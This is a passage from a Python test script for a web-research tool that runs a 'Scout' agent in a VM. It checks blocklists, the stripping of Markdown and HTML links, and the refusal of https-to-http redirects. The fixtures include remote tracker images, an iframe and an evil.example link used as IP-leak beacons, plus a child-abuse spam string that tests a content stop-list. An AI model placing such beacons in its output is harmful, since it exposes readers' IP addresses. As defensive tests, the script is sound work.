    sb2 = S.Scout({'question': 'q', 'profile': 'short', 'network': 'warp'}, tmp / 'wide3', chat=FakeQwen(), fetcher=lambda u, t: (BAD_SX, 'application/json', len(BAD_SX)), engines=ENG); sb2.round = 1
    rr = sb2.search('web', 'anything')
    check('blocklist: matching results are dropped before the model sees them', [x['url'] for x in rr] == ['https://a.example/'] and sb2.blocked_counts == {'custom': 1}, rr)
    BADP = WEB_PAGE.replace('Sources should use Tor Browser.', 'Sources should use Tor Browser. forbiddenwordxyz')
    sb3 = S.Scout({'question': 'q', 'profile': 'short', 'network': 'warp'}, tmp / 'wide4', chat=FakeQwen(), fetcher=lambda u, t: (BADP, 'text/html', len(BADP)), engines=ENG); sb3.round = 1
    check('blocklist: a matching page is dropped unread and its site blocked', sb3.load(dict(url='https://c.example/p', title='t', snippet='', kind='web', label='', engine='x', marked=False)) is None and 'c.example' in sb3.blocked_hosts)
    gb = tmp / 'wide-gate'; shutil.copytree(out, gb)
    (gb / 'dossier.jsonl').write_text(json.dumps(dict(notes[0], claim='about forbiddenwordxyz')) + '\n')
    rg = Gt.gate(gb, tmp / 'wide-gate-clean')
    check('blocklist: the host gate applies it to notes too', rg['notes'] == 0 and any('block-list (testcat)' in r_['why'] for r_ in rg['refused']), rg['refused'])
finally:
    S.BLOCKLIST = saved

# ------------------------------------------------------------------ audit 2026-12-19
leak = tmp / 'leak'; shutil.copytree(out, leak)
ln = dict(notes[0], claim='Fact ![x](http://tracker.example/p.png) <img src=http://tracker.example/i>', quote=notes[0]['quote'])
(leak / 'dossier.jsonl').write_text(json.dumps(ln) + '\n' + json.dumps(dict(notes[0], id=2, claim='buy child porn here')) + '\n')
(leak / 'report.md').write_text('See [n1] ![p](http://tracker.example/r.png) <iframe src="http://x.example"></iframe> [c](http://evil.example)\n[ref]: http://tracker.example/ref.png\n')
rl = Gt.gate(leak, tmp / 'leak-clean'); gmd = (tmp / 'gate.md').read_text(); crep = (tmp / 'leak-clean' / 'report.md').read_text()
import re as _re
def live(md): return _re.search(r'(?<!\\)!\[|<img|<iframe|(?<!\\)\]\(http|^\[ref\]:', md, _re.M)
check('audit: no remote image, HTML or live link survives into gate.md (real-IP leak in Markdown previewers)', not live(gmd), [l for l in gmd.splitlines() if 'tracker' in l or 'iframe' in l])
check('audit: same for the clean report the builder and Aman read', not live(crep), crep)
check('audit: citations still readable after escaping', '[n1]' in crep)
check('audit: the gate applies the content stop-list itself (scout VM is untrusted)', any(r['why'].startswith('block-list (child-abuse)') for r in rl['refused']) and rl['notes'] == 1, rl['refused'])
# Tor: clear-web http is upgraded, https->http redirects refused
seen = []
def rec(url, t):
    seen.append(url); return WEB_PAGE, 'text/html', len(WEB_PAGE)
st_ = S.Scout({'question': 'q', 'profile': 'short', 'network': 'tor'}, tmp / 'audit1', chat=FakeQwen(), fetcher=rec, engines=ENG); st_.round = 1
st_.load(dict(url='http://plain.example.org/a', title='t', snippet='', kind='web', label='', engine='x', marked=False))
check('audit: in Tor mode clear-web http is fetched as https first', seen == ['https://plain.example.org/a'], seen)
sw = S.Scout({'question': 'q', 'profile': 'short', 'network': 'warp'}, tmp / 'audit2', chat=FakeQwen(), fetcher=rec, engines=ENG); sw.round = 1; seen.clear()
sw.load(dict(url='http://plain.example.org/b', title='t', snippet='', kind='web', label='', engine='x', marked=False))
check('audit: WARP mode leaves http as it is', seen == ['http://plain.example.org/b'], seen)
import urllib.request as _u, urllib.error as _ue
nd = S.NoDowngrade()
try: nd.redirect_request(_u.Request('https://a.example/'), None, 302, 'Found', {}, 'http://a.example/'); down = 'allowed'
except _ue.HTTPError: down = 'refused'
check('audit: https -> http redirect refused', down == 'refused')
check('audit: https -> https redirect still followed', nd.redirect_request(_u.Request('https://a.example/'), None, 302, 'Found', {}, 'https://b.example/') is not None)
# a killed research run still stops and removes its VM
os.environ['CACHY_RESEARCH_JOBS'] = str(tmp / 'jobs')
import importlib.util as _iu, signal as _sig
_spec = _iu.spec_from_file_location('research_t', SRC / 'research.py'); R = _iu.module_from_spec(_spec); _spec.loader.exec_module(R)
calls, vm = [], {'scout-killed': None}
def fake_cachy(*args, timeout=600, check=True):
    calls.append(args[0])
    if args[0] == 'create': vm['scout-killed'] = 'stopped'
    if args[0] == 'start': vm['scout-killed'] = 'running'
    if args[0] == 'stop': vm['scout-killed'] = 'stopped'
    if args[0] == 'destroy': vm['scout-killed'] = None
    if args[0] == 'exec': os.kill(os.getpid(), _sig.SIGTERM)      # like `kill PID` during the scout run
    return R.sp.CompletedProcess(args, 0, '', '')
R.cachy = fake_cachy; R.qwen_up = lambda: True; R.state = lambda n: 'running' if n == 'searxng' else vm.get(n)
old_handlers = {sg: _sig.getsignal(sg) for sg in (_sig.SIGTERM, _sig.SIGHUP, _sig.SIGINT)}
rc = R.main(['run', 'killed', 'Which outlets run SecureDrop?'])
for sg, h in old_handlers.items(): _sig.signal(sg, h)
check('audit: SIGTERM during a run stops and destroys the scout VM (was left running with network)', rc == 130 and 'stop' in calls and calls[-1] == 'destroy' and vm['scout-killed'] is None, (rc, calls))

print('SEARCH UNIT:', 'PASS' if ok_all else 'FAIL')
sys.exit(0 if ok_all else 1)
